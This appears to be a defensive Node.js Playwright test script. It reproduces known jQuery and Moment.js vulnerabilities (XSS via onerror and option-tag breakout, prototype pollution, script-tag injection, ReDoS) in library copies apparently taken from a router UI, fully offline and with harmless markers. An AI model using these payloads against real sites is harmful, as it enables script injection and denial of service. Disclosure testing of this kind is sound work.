/* Offline regression tests ONLY. All browser requests fulfilled/aborted locally.
 * No router URL is present in this runner; downloaded bytes are loaded from disk.
 * Harmless payload effects: an in-memory marker or one prototype property.
 * These synthetic calls do NOT establish an attacker input path in router UI.
 */
"use strict";
const fs = require("node:fs");
const path = require("node:path");
const crypto = require("node:crypto");
const os = require("node:os");
const { spawnSync } = require("node:child_process");
const { chromium } = require("playwright");
const root = __dirname;
const evidence = path.join(root, "evidence");
const out = path.resolve(root, process.env.RESULT_DIR || "results");
if (fs.existsSync(out)) throw new Error("Refusing to overwrite results; set a new RESULT_DIR");
fs.mkdirSync(out);
const sha = data => crypto.createHash("sha256").update(data).digest("hex");
const collection = JSON.parse(fs.readFileSync(path.join(evidence, "collection.json")));
for (const entry of collection.assets) {
  if (sha(fs.readFileSync(path.join(evidence, entry.file))) !== entry.sha256)
    throw new Error("Evidence hash mismatch: " + entry.file);
}

const tests = [
  {
    cve: "CVE-2012-6708", description: "Selector string misinterpreted as HTML",
    run: async page => page.evaluate(async () => {
      window.__bellMarker = "";
      let error = null;
      try {
        jQuery('element[attribute=\'<img src="/missing-marker.png" onerror="window.__bellMarker=12345">\']').appendTo("#fixture");
      } catch (e) { error = e.message; }
      await new Promise(r => setTimeout(r, 100));
      return { observed: window.__bellMarker === 12345, marker: window.__bellMarker, error };
    })
  },
  {
    cve: "CVE-2015-9251", description: "Cross-origin Ajax auto-executes JavaScript without dataType",
    run: async page => page.evaluate(async () => {
      window.__bellMarker = "";
      await new Promise(resolve => {
        jQuery.ajax({ url: "https://fixture.invalid/fixture-script", timeout: 1000 }).always(resolve);
      });
      return { observed: window.__bellMarker === "ajax-marker", marker: window.__bellMarker };
    })
  },
  {
    cve: "CVE-2019-11358", description: "Deep extend pollutes Object.prototype",
    run: async page => page.evaluate(() => {
      delete Object.prototype.bellDisclosureMarker;
      const input = JSON.parse('{"__proto__":{"bellDisclosureMarker":"prototype-marker"}}');
      jQuery.extend(true, {}, input);
      const inherited = ({}).bellDisclosureMarker;
      delete Object.prototype.bellDisclosureMarker;
      return { observed: inherited === "prototype-marker", inherited: inherited || null, cleaned: !({}).bellDisclosureMarker };
    })
  },
  {
    cve: "CVE-2020-11023", description: "Option wrapping turns inert markup into active event handler",
    run: async page => page.evaluate(async () => {
      window.__bellMarker = "";
      const payload = '<option><style></option></select><img src="/missing-marker.png" onerror="window.__bellMarker=\'option-marker\'"></style>';
      const native = document.createElement("div");
      document.body.appendChild(native);
      native.innerHTML = payload;
      await new Promise(r => setTimeout(r, 100));
      const nativeMarker = window.__bellMarker;
      native.remove();
      window.__bellMarker = "";
      jQuery("#fixture").html(payload);
      await new Promise(r => setTimeout(r, 100));
      return { observed: !nativeMarker && window.__bellMarker === "option-marker", nativeMarker, jqueryMarker: window.__bellMarker };
    })
  },
  {
    cve: "CVE-2020-7656", description: "load with selector fails to strip whitespace script closing tag",
    run: async page => page.evaluate(async () => {
      window.__bellMarker = "";
      await new Promise(resolve => jQuery("#fixture").load("/fixture-fragment #fragment", resolve));
      return { observed: window.__bellMarker === "load-marker", marker: window.__bellMarker };
    })
  }
];

async function main() {
  // Host Chromium lacks shared libraries on this VM. The supported runner uses
  // a pinned rootless Docker image, no network, no capabilities, read-only work
  // tree, and rootless UID mapping to the unprivileged host user. No host policy changes.
  const containerIsolation = process.env.BELL_OFFLINE_CONTAINER === "1";
  if (containerIsolation) {
    if (!fs.existsSync("/.dockerenv") ||
        Object.values(os.networkInterfaces()).flat().some(i => !i.internal))
      throw new Error("Offline container must have loopback interfaces only");
  }
  const browser = await chromium.launch({ headless: true, chromiumSandbox: !containerIsolation });
  const report = {
    tested_utc: new Date().toISOString(), node: process.version,
    playwright: require("playwright/package.json").version, chromium: browser.version(),
    isolation: containerIsolation
      ? "Rootless Docker; network=none (interfaces checked); container UID 0 maps to unprivileged host user; capabilities dropped; no-new-privileges; read-only input; Chromium internal sandbox disabled inside this outer boundary. Every page request fulfilled/aborted locally."
      : "Chromium sandbox enabled; every page request locally fulfilled or aborted",
    test_scope: "Synthetic component-level regression tests, not end-to-end router exploitation",
    collection_utc: collection.collected_utc,
    tests: [], moment_duration_profile: []
  };
  try {
    for (const variant of ["router", "control"]) {
      for (const test of tests) {
        const context = await browser.newContext({ serviceWorkers: "block", viewport: { width: 1280, height: 940 } });
        const requests = [];
        await context.route("**/*", async route => {
          const u = new URL(route.request().url());
          let body, contentType = "text/plain", status = 200;
          if (u.origin === "http://component.invalid" && u.pathname === "/") {
            body = '<!doctype html><meta charset="utf-8"><title>Offline component test</title><div id="fixture"></div><script src="/jquery.js"></script>';
            contentType = "text/html";
          } else if (u.origin === "http://component.invalid" && u.pathname === "/jquery.js") {
            body = fs.readFileSync(path.join(evidence, `jquery-${variant}.js`)); contentType = "application/javascript";
          } else if (u.origin === "https://fixture.invalid" && u.pathname === "/fixture-script") {
            body = 'window.__bellMarker="ajax-marker";'; contentType = "text/javascript";
          } else if (u.origin === "http://component.invalid" && u.pathname === "/fixture-fragment") {
            body = '<div id="fragment"><script>window.__bellMarker="load-marker";</script ></div>';
            contentType = "text/html";
          } else if (u.origin === "http://component.invalid" && u.pathname === "/missing-marker.png") {
            body = "missing"; status = 404;
          } else {
            requests.push({ url: u.href, action: "aborted" });
            return route.abort();
          }
          requests.push({ url: u.href, action: "fulfilled-from-memory", status });
          return route.fulfill({ status, contentType, body, headers: { "Access-Control-Allow-Origin": "*" } });
        });
        const page = await context.newPage();
        await page.goto("http://component.invalid/");
        await page.waitForFunction(() => window.jQuery);
        const result = await test.run(page);
        report.tests.push({ cve: test.cve, description: test.description, variant,
          jquery_version: await page.evaluate(() => jQuery.fn.jquery), ...result, requests });
        await context.close();
      }
    }
    // Small, capped timing samples in killable local Node subprocesses, no browser
    // page or router receives these inputs. Timing is supporting evidence only.
    for (const variant of ["router", "control"]) {
      for (const length of [1000, 2000, 4000, 8000]) {
        const child = spawnSync(process.execPath, ["-e", `
          const moment=require(${JSON.stringify(path.join(evidence, `moment-${variant}.js`))});
          moment.duration("-111");
          const s="-"+"1".repeat(${length});
          const start=process.hrtime.bigint(); moment.duration(s);
          console.log(JSON.stringify({version:moment.version,ms:Number(process.hrtime.bigint()-start)/1e6}));
        `], { timeout: 2000, encoding: "utf8", maxBuffer: 10000 });
        report.moment_duration_profile.push({ variant, length, exit_status: child.status,
          timeout: child.error?.code === "ETIMEDOUT",
          sample: child.status === 0 ? JSON.parse(child.stdout) : null });
        if (child.status !== 0) break;
      }
    }
    fs.writeFileSync(path.join(out, "results.json"), JSON.stringify(report, null, 2) + "\n");
    const summary = await browser.newContext({ serviceWorkers: "block", viewport: { width: 1440, height: 1100 } });
    await summary.route("**/*", route => route.abort());
    const page = await summary.newPage();
    const rows = tests.map(t => {
      const a = report.tests.find(r => r.cve === t.cve && r.variant === "router");
      const b = report.tests.find(r => r.cve === t.cve && r.variant === "control");
      return `<tr><td>${t.cve}</td><td>${t.description}</td><td>${a.observed ? "REPRODUCED" : "NOT REPRODUCED"}</td><td>${b.observed ? "REPRODUCED" : "NOT REPRODUCED"}</td></tr>`;
    }).join("");
    await page.setContent(`<!doctype html><meta charset="utf-8"><style>body{font:18px sans-serif;margin:48px;color:#182330}h1{font-size:30px}table{border-collapse:collapse;width:100%}td,th{border:1px solid #aaa;padding:14px;text-align:left}th{background:#e7edf2}p{line-height:1.55}pre{font-size:14px;white-space:pre-wrap;background:#f3f5f7;padding:18px}</style><h1>Giga Hub 2.0: isolated component regression evidence</h1><p><b>Not a screenshot of a live router exploit.</b> Synthetic inputs were passed to downloaded router libraries in fresh Chromium contexts inside a network-disabled rootless container. All page requests were locally intercepted; no router requests were made by the tests.</p><p>UTC: ${report.tested_utc}<br>Chromium ${report.chromium}; Playwright ${report.playwright}<br>Router copy: jQuery 1.8.3; patched comparison: jQuery 3.5.1 (historical control, not a current-version recommendation)</p><table><tr><th>CVE</th><th>Test</th><th>Router-served bytes</th><th>Patched control</th></tr>${rows}</table><p><b>Interpretation:</b> A reproduced component behavior does not demonstrate that an attacker can reach it through the router's real inputs, bypass authentication, change configuration, or compromise other devices.</p><pre id="hashes"></pre>`);
    await page.locator("#hashes").textContent(); // Ensure DOM exists before filling.
    await page.locator("#hashes").evaluate((el, text) => { el.textContent = text; },
      collection.assets.filter(a => a.file.endsWith("-router.js")).map(a => `${a.file}\nRaw SHA-256: ${a.sha256}\nUpstream comparison after normalization: ${a.equal_after_crlf_normalization_and_outer_strip}`).join("\n\n"));
    await page.screenshot({ path: path.join(out, "component-regressions.png"), fullPage: true });
    await page.pdf({ path: path.join(out, "component-regressions.pdf"), format: "A4", printBackground: true });
    const profile = report.moment_duration_profile.map(r => `${r.variant.padEnd(8)} length=${String(r.length).padEnd(5)} ${r.sample ? r.sample.ms.toFixed(3) + " ms" : "bounded worker stopped"}`).join("\n");
    await page.setContent('<!doctype html><meta charset="utf-8"><style>body{font:20px sans-serif;margin:48px}pre{font:20px monospace;line-height:1.6;background:#f3f5f7;padding:24px}p{line-height:1.6}</style><h1>Moment.js: bounded offline duration profile</h1><p>Not a router denial-of-service test. Only downloaded library copies ran in local killable Node subprocesses, with a 2-second cap per sample. One timing sample per size; not a statistical benchmark.</p><pre id="profile"></pre><p>Router library: 2.10.6. Historical patched comparison: 2.29.4.<br>CVE-2016-4055 concerns long input to moment.duration().<br>These measurements do not establish a malicious-input path in the router UI or a router-wide outage.</p>');
    await page.locator("#profile").evaluate((el, text) => { el.textContent = text; }, profile);
    await page.screenshot({ path: path.join(out, "moment-profile.png"), fullPage: true });
    await summary.close();
    console.log(JSON.stringify({ output: out, tests: report.tests.map(({cve,variant,observed}) => ({cve,variant,observed})), moment_duration_profile: report.moment_duration_profile }, null, 2));
    const unexpected = report.tests.some(r => r.variant === "control" && r.observed);
    if (unexpected) process.exitCode = 2;
  } finally { await browser.close(); }
}
main().catch(e => { console.error(e); process.exitCode = 1; });
